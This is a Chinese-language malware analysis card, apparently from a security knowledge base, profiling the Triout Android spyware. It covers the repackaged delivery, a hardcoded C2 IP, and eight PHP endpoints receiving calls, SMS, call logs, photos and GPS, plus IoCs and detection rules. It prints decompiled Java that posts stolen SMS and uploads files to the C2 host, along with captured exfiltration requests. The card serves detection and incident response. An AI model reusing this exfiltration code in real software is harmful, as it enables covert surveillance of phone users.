---
id: mobile-android-triout-spyware-repackaged-php-endpoint-c2-profile
title: Triout Android 间谍软件框架：重打包正常 App，硬编码 IP + 分功能 PHP 端点（outcall3/incall3/calllog/script3/gps3/upcc/pps/upcal）HTTP 外传通话/SMS/通话记录/照片/GPS，未混淆 + Google 调试证书签名
type: scenario
domain: mobile
path: mobile/android
technique: triout-android-spyware-php-endpoint-c2-profile
tags:
- mobile
- android
- malware
- spyware
- rat
- c2
- http
- php
- exfiltration
- repackaged
- triout
- indicator
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1440
  verified_at: '2026-12-20T21:25:48+08:00'
  notes: 已对照原文与图 01-16、19、21 核对：重打包形态（psp.jsp.datamd 包、单字母类）、v 单例硬编码 IP（原文已打码，卡内以 <硬编码IP>/188.x.x.x 脱敏）、8 个 PHP 端点与表单字段表、HttpClient UA、Apache/2.4.4 PHP/5.4.12 'ok'、multipart boundary ******/uploaded_file/1MB、COMPSM 隐藏图标死代码、证书 SHA-1 与代为签名的调试证书信息均一致；无真实 C2 IP/域名/邮箱泄露，无来源方/作者名。
url: /docs/mobile/android/mobile-android-triout-spyware-repackaged-php-endpoint-c2-profile/
draft: false
kb_aliases:
- Triout
- Triout spyware
- Triout Android 间谍软件
- psp.jsp.datamd
- 208822308.apk
- /outcall3.php
- /incall3.php
- /calllog.php
- /script3.php
- /gps3.php
- /upcc.php
- /pps.php
- /upcal.php
---

## 一句话结论

Triout 是 2018 年公开报告的 Android 间谍软件框架：以重打包正常应用（原包 `com.xapps.SexGameForAdults`，恶意样本 `208822308.apk`）的方式投递，在原 App 之外附加包名 `psp.jsp.datamd` 的恶意代码，通过**硬编码 IP 的明文 HTTP C2 + 一组按功能划分的 PHP 端点**（`/outcall3.php`、`/incall3.php`、`/calllog.php`、`/script3.php`、`/gps3.php`、`/upcc.php`、`/pps.php`、`/upcal.php`）外传通话事件、SMS、通话记录、前后摄照片与 GPS；样本未做混淆、用 Google 调试证书签名。

## 原理

- **投递形态（重打包）**：恶意 APK 与原 App 的图标、启动页、各界面截图几乎完全一致；原文比对显示大部分代码/功能也与原 App 相同，恶意逻辑集中在新增的 `psp.jsp.datamd` 包（`AUTV/CLG/CLGSMS/CMSRV/COMPSM/GFSERV/GVB/HICHI/INCALL/INSM/MHAOT/NTER/OUCLRC/PCLG/PRSTSRV/SMCHG/SNLSGMS/SNSRV/SNCSNRC/VBCC` 及 `a/aa…an` 等大量单字母类）。原 App 2016 年曾在 Google Play 上架、后被移除，恶意样本 2018-05-15 上传 VirusTotal。
- **C2 主机**：硬编码在静态单例类 `v` 中——`private static final v e = new v("<硬编码IP>")`，`v.c()` 返回该单例，`b()` 返回 IP 字符串（原文截图对 IP 打码，可见为 `188.x` 段），`a()` 返回一个默认 `"0"` 的静态 ID（通常作为表单里的 `pid`）。C2 自 2018 年 5 月起运行。
- **通信方式**：明文 HTTP POST，客户端为旧版 Apache HttpClient（`User-Agent: Apache-HttpClient/UNAVAILABLE (java 1.4)`，`Content-Type: application/x-www-form-urlencoded`）；抓包中服务端响应头为 `Apache/2.4.4 (Win64) PHP/5.4.12`，成功返回 `ok`。每个数据功能对应一个独立 PHP 端点，公共字段 `pid` 标识设备：

  | 端点 | 功能 | 表单字段 |
  |---|---|---|
  | `/outcall3.php` | 拨出电话事件 | `pid`, `callid` |
  | `/incall3.php` | 接入电话事件 | `pid`, `callid` |
  | `/script3.php` | SMS | `pid`, `smsbody`（URLEncoder UTF-8）, `smssender` |
  | `/calllog.php` | 通话记录（`content://call_log/calls`） | `pid`, `callname`（URLEncoder UTF-8）, `callnum`, `calldate`, `calltype`, `callduration` |
  | `/gps3.php` | GPS 坐标 | `pid`, `lat`, `long` |
  | `/upcc.php` | 相机线程入口（`cam started` 后 `new Thread(new i(this, a)).start()`） | — |
  | `/pps.php` | 照片文件上传（multipart） | 文件域 `uploaded_file` |
  | `/upcal.php` | 文件上传（带 `Context` 的重载，HTTP 200 后删本地文件） | 文件域 `uploaded_file` |

- **文件上传实现**：`HttpURLConnection` 手工拼 `multipart/form-data`，边界 `boundary=******`（正文以 `--******` 分隔、结尾 `--******--`），`Content-Disposition: form-data; name="uploaded_file";filename="<路径>"`，按 1MB（`1048576`）分块读写；`/upcal.php` 版本在 HTTP 200 后 `new File(str).delete()` 删除本地文件；`/pps.php` 版本读取响应并在 200 时记 `File Upload Complete`。
- **其他能力（详见关联卡）**：`MediaRecorder` 通话录音（存 `files/prefix/*.db2`）；前后摄像头枚举 + `takePicture` 拍照；SMS/通话记录/GPS 经 `ContentResolver`/定位服务采集后走上述端点。
- **隐藏组件（死代码）**：`COMPSM` Activity 的 `onCreate` 调 `getPackageManager().setComponentEnabledSetting(new ComponentName(this, COMPSM.class), 2, 1)`（`COMPONENT_ENABLED_STATE_DISABLED` + `DONT_KILL_APP`）可隐藏桌面图标，但原文明确该功能未被使用、也未被任何地方引用。
- **签名与混淆**：APK 用 Google 调试证书签名（`SHA-1: 61ed377e85d386a8dfee6b864bd85b0bfaa5af81`，`CN=Android, O=Android, EA=android@android.com`）；样本无混淆、无壳，解包 `.apk` 即可看到全部源码，原文判断框架仍在开发/测试中。

## 触发条件

- **识别条件（静态）**：APK 内存在 `psp.jsp.datamd` 包；存在含硬编码 IP 的 `v` 单例类；含上述 PHP 端点字符串与 `uploaded_file`、`******` 边界字符串；使用 Google 调试证书签名；申请录音/SMS/通话记录/相机/定位等全套敏感权限（原文未列出完整权限清单）。
- **识别条件（动态/流量）**：HTTP 80 明文 POST 到上述端点，UA 为 `Apache-HttpClient/UNAVAILABLE (java 1.4)`，表单含 `pid` + 业务字段，响应 `ok`；设备联网可达硬编码 C2 IP。
- **适用**：应用于授权恶意样本分析、检测规则编写与应急排查。

## 利用步骤

1. 解包 APK（无混淆、无壳），用 jadx 直接读源码；定位新增的 `psp.jsp.datamd` 包与 `v` 单例类，读出硬编码 C2 IP 与默认 `"0"` 的设备 ID。
2. `grep` 端点字符串 `outcall3.php`、`incall3.php`、`calllog.php`、`script3.php`、`gps3.php`、`upcc.php`、`pps.php`、`upcal.php`，逐个端点回看对应的 HttpPost 封装函数与字段（见上表）。
3. 复核文件上传路径：搜索 `uploaded_file`、`multipart/form-data;boundary=`、`1048576`，确认 `/upcal.php` 与 `/pps.php` 两套手工 multipart 上传实现。
4. 抓包对照：tcpdump 中观察 `/outcall3.php`、`/incall3.php`（`pid=0&callid=123456789`）、`/script3.php`（`pid=0&smsbody=nullmymessagegoeshere&smssender=123456789`）等请求与 `ok` 响应。
5. 在测试设备上检查 `context.getFilesDir().getParent() + "/prefix/"` 目录下的 `.db2` 录音与照片文件；核对 `Log` 标签与字符串（`Postdata`、`upload is gone`、`PhotoHandler called`、`cam started` 等）。
6. 检查签名证书是否为 Google 调试证书、代码是否混淆，归档 IoC（端点、字段、字符串、证书指纹）。

## PoC

抓包样例（原文 TCPDUMP 截图）：

```text
POST /outcall3.php HTTP/1.1
Content-Length: 22
Content-Type: application/x-www-form-urlencoded
Host: 188.x.x.x
Connection: Keep-Alive
User-Agent: Apache-HttpClient/UNAVAILABLE (java 1.4)

pid=0&callid=123456789
=> HTTP/1.1 200 OK ... Server: Apache/2.4.4 (Win64) PHP/5.4.12 ... ok

POST /incall3.php  ...  pid=0&callid=123456789  => ok
POST /script3.php  ...  pid=0&smsbody=nullmymessagegoeshere&smssender=123456789  => ok
```

短信外传函数（反编译）：

```java
public String a(String str, String str2, String str3) {
    HttpClient defaultHttpClient = new DefaultHttpClient();
    HttpUriRequest httpPost = new HttpPost("http://" + this.d + "/script3.php");
    List arrayList = new ArrayList(3);
    arrayList.add(new BasicNameValuePair("pid", str));
    arrayList.add(new BasicNameValuePair("smsbody", URLEncoder.encode(str2, "UTF-8")));
    arrayList.add(new BasicNameValuePair("smssender", str3));
    httpPost.setEntity(new UrlEncodedFormEntity(arrayList));
    Log.i("Postdata", str2);
    defaultHttpClient.execute(httpPost);
    return "ok";
}
```

手工 multipart 上传（`/upcal.php` 版本节选）：

```java
this.m = "http://" + this.l + "/upcal.php";
String str2 = "\r\n"; String str3 = "--"; String str4 = "******";
httpURLConnection.setRequestMethod("POST");
httpURLConnection.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + str4);
dataOutputStream.writeBytes(new StringBuilder(String.valueOf(str3)).append(str4).append(str2).toString());
dataOutputStream.writeBytes("Content-Disposition: form-data; name=\"uploaded_file\";filename=\"" + str + "\"" + str2);
int min = Math.min(fileInputStream.available(), 1048576);
// ... 200 后: new File(str).delete();
```

## 变体与关联

- 关联：[[mobile-android-spyware-mediarecorder-call-recording-prefix-db2-post-callid]]（同类样本的通话录音实现）；[[mobile-android-spyware-camera-facing-enum-takepicture-onpicturetaken-multipart-pps-upload]]（同类样本的前后摄拍照实现）。
- 关联（其他 Android 间谍软件家族画像）：[[mobile-android-ahmyth-rat-static-command-map]]、[[mobile-android-anubis-banker-command-map]]、[[mobile-android-bitter-photos-apk-rat-multisource-exfil]]、[[mobile-android-droidjack-sandrorat-controller-module-command-map]]、[[mobile-android-spymax-telegram-phishing-accessibility-keylogger-gzip-c2]]。
- 变体：同框架换端点名/字段名；把 HttpClient 换 `HttpURLConnection`；`upcc.php` 仅用于启动相机线程，具体语义原文未展开。

## 检测与防御

- **静态检测**：包名 `psp.jsp.datamd`；字符串 `/outcall3.php`、`/incall3.php`、`/calllog.php`、`/script3.php`、`/gps3.php`、`/upcc.php`、`/pps.php`、`/upcal.php`、`uploaded_file`、`boundary=******`、`Postdata`、`upload is gone`、`PhotoHandler called`、`cam started`；Google 调试证书签名（SHA-1 `61ed377e85d386a8dfee6b864bd85b0bfaa5af81`）且非开发者自用。
- **流量检测**：`User-Agent: Apache-HttpClient/UNAVAILABLE (java 1.4)` 的明文 HTTP POST 到 PHP 端点；表单字段 `pid/smsbody/smssender/callname/callnum/calldate/calltype/callduration/lat/long/callid`；multipart 边界 `******`、文件域 `uploaded_file`；响应体 `ok`。
- **处置**：对命中 IoC 的样本做卸载/隔离与阻断 C2 IP；提醒 2018 年前后安装过可疑重打包应用的设备排查通话/短信/照片泄露；应用商店侧对重打包 + 调试证书签名 + 异常权限组合做拦截。
